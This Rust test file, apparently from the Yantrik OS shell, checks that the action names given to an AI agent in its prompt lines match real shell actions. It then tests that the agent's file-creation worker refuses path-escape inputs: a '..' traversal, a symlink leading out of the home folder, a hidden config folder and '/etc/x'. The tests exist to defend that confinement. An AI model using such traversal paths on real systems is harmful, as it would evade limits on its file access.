    fn the_names_a_mind_is_told_are_the_shells_files_actions() {
        let surface = [include_str!("control_files.rs"), include_str!("control_files_cursor.rs")].concat();
        for (file, marker) in [
            (include_str!("../../../harnesses/lib/yantrik_harness.py"), "FILES_LINE = ("),
            (include_str!("../../../deploy/yantrik-os/yos-mcp"), "FILES_DOOR = ("),
        ] {
            let at = file.find(marker).expect(marker);
            let sentence = &file[at..at + file[at..].find(")\n").unwrap()];
            let names: Vec<&str> = sentence
                .split(|c: char| !(c.is_ascii_alphanumeric() || c == '_'))
                .filter(|w| w.starts_with("files_"))
                .collect();
            assert!(names.len() >= 5, "{marker}: {names:?}");
            for name in names {
                assert!(surface.contains(&format!("\"{name}\"")), "{name} is not a shell action any more");
            }
        }
        let a = include_str!("../../../harnesses/lib/yantrik_harness.py");
        let b = include_str!("../../../deploy/yantrik-os/yos-mcp");
        let line = |f: &str, m: &str| f[f.find(m).unwrap()..].split(")\n").next().unwrap().split('"').skip(1).step_by(2).collect::<String>();
        assert_eq!(line(a, "FILES_LINE = ("), line(b, "FILES_DOOR = ("), "one sentence, said the same everywhere");
    }

    /// #1882 part 3: every action and argument the everyday line tells a mind is on the shell's real
    /// surface: renaming one fails here, not on a person's desktop. (`new_note` and `add_event` are
    /// the Notes and Calendar surfaces, read from their own sources.)
    #[test]
    fn the_everyday_names_are_the_shells_actions() {
        let line = {
            let f = include_str!("../../../harnesses/lib/yantrik_harness.py");
            let from = f.find("EVERYDAY_LINE = (").expect("EVERYDAY_LINE");
            f[from..].split(")\n").next().unwrap().split('"').skip(1).step_by(2).collect::<String>()
        };
        let door = {
            let f = include_str!("../../../deploy/yantrik-os/yos-mcp");
            let from = f.find("EVERYDAY_DOOR = (").expect("EVERYDAY_DOOR");
            f[from..].split(")\n").next().unwrap().split('"').skip(1).step_by(2).collect::<String>()
        };
        assert_eq!(line, door, "one text, said the same everywhere");
        let shell = [
            include_str!("control.rs"),
            include_str!("control_levels_actions.rs"),
            include_str!("control_files.rs"),
            include_str!("control_world_time.rs"),
        ]
        .concat();
        for name in ["open_app", "set_volume", "set_brightness", "files_new_folder", "files_new_file", "files_find", "time_in"] {
            assert!(line.contains(name), "{name} is not in the line");
            assert!(shell.contains(&format!("\"{name}\"")), "{name} is not a shell action any more");
        }
        // A text file is found, then opened by the editor's own `open {path}`: `files_open` is refused to
        // a mind for every kind (`agent_verdict`), so the line never names it.
        assert!(line.contains("`editor`: open path") && !line.contains("files_open"), "{line}");
        let editor = include_str!("../../../apps/text-editor/src/intents/documents.rs");
        let open = &editor[editor.find("\"open\",").expect("the editor's open act")..];
        assert!(open[..open.find("add(").unwrap()].contains("\"path\""), "the editor's `open` takes `path`");
        assert!(include_str!("../../../crates/yantrik-ipc-contracts/src/framework_apps.rs").contains("\"editor\", \"Editor\""), "`editor` is the editor's surface id");
        for arg in ["level", "name", "text", "words", "path"] {
            assert!(shell.contains(&format!("Param::text(\"{arg}\")")) || shell.contains(&format!("Param::integer(\"{arg}\")")), "{arg}");
        }
        let notes = include_str!("../../../apps/notes/src/tests/parity.rs");
        assert!(notes.contains("name: \"new_note\"") && notes.contains("(\"title\", true"), "new_note takes a title");
        // `os_act calendar add_event` is the Calendar app's own action: title, date and time, not the
        // calendar service's start and end (which it refuses).
        let calendar = include_str!("../../../apps/calendar/src/intents/writing.rs");
        let declared = &calendar[calendar.find("Action::new(\"add_event\"").expect("calendar add_event")..];
        let declared = &declared[..declared.find("|a| Ok(Command::Add").unwrap()];
        for arg in ["title", "date", "time", "reminder_minutes"] {
            assert!(declared.contains(&format!("(\"{arg}\")")), "add_event {arg}");
        }
        assert!(line.contains("add_event title, date, time") && !line.contains("start, end"), "{line}");
    }
}

/// #1903: a whole path in `name` is split by `control_files_cursor::make_target`, then the worker
/// judges the folder as it judges a `parent`. These run the split and the worker together.
#[cfg(test)]
mod path_in_name_tests {
    use super::*;
    use crate::control_files_cursor::{make_target, Make};

    fn scratch(name: &str) -> std::path::PathBuf {
        let dir = std::env::temp_dir().join(format!("yantrik-files-pathname-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::canonicalize(&dir).unwrap()
    }

    fn run(home: &std::path::Path, name: &str) -> Result<Value, String> {
        let _home = crate::test_home::Home::at(home);
        match make_target(&json!({ "name": name }), false, "~", home)? {
            Make::In { dir, name, .. } => make_text_checked(&dir, &name, "hi", home),
            Make::Levels(_) => unreachable!("a file is never made in levels"),
        }
    }

    #[test]
    fn a_path_in_name_makes_the_file_where_a_parent_would() {
        let home = scratch("ok");
        std::fs::create_dir(home.join("sub")).unwrap();
        for name in ["~/x.txt".to_string(), "~/sub/y.txt".to_string(), format!("{}/z.txt", home.display())] {
            assert_eq!(run(&home, &name).unwrap()["kind"], "file", "{name}");
        }
        assert_eq!(std::fs::read_to_string(home.join("sub/y.txt")).unwrap(), "hi");
    }

    #[test]
    fn a_path_in_name_is_refused_as_a_parent_is() {
        let root = scratch("refused");
        let home = root.join("home");
        let outside = root.join("outside");
        std::fs::create_dir_all(home.join(".config")).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        std::os::unix::fs::symlink(&outside, home.join("out")).unwrap();
        std::fs::write(home.join("there.txt"), "precious").unwrap();
        assert!(run(&home, "~/.config/x").is_err(), "a hidden folder");
        assert!(run(&home, "~/../other/x").is_err(), "..");
        assert!(run(&home, "~/out/x").is_err(), "a link out of the home");
        assert!(!outside.join("x").exists());
        let again = run(&home, "~/there.txt").unwrap();
        assert!(again.get("existed").is_some() && again.get("created").is_none());
        assert_eq!(std::fs::read_to_string(home.join("there.txt")).unwrap(), "precious", "never replaced");
        assert!(run(&home, "/etc/x").is_err(), "outside the home");
    }
}
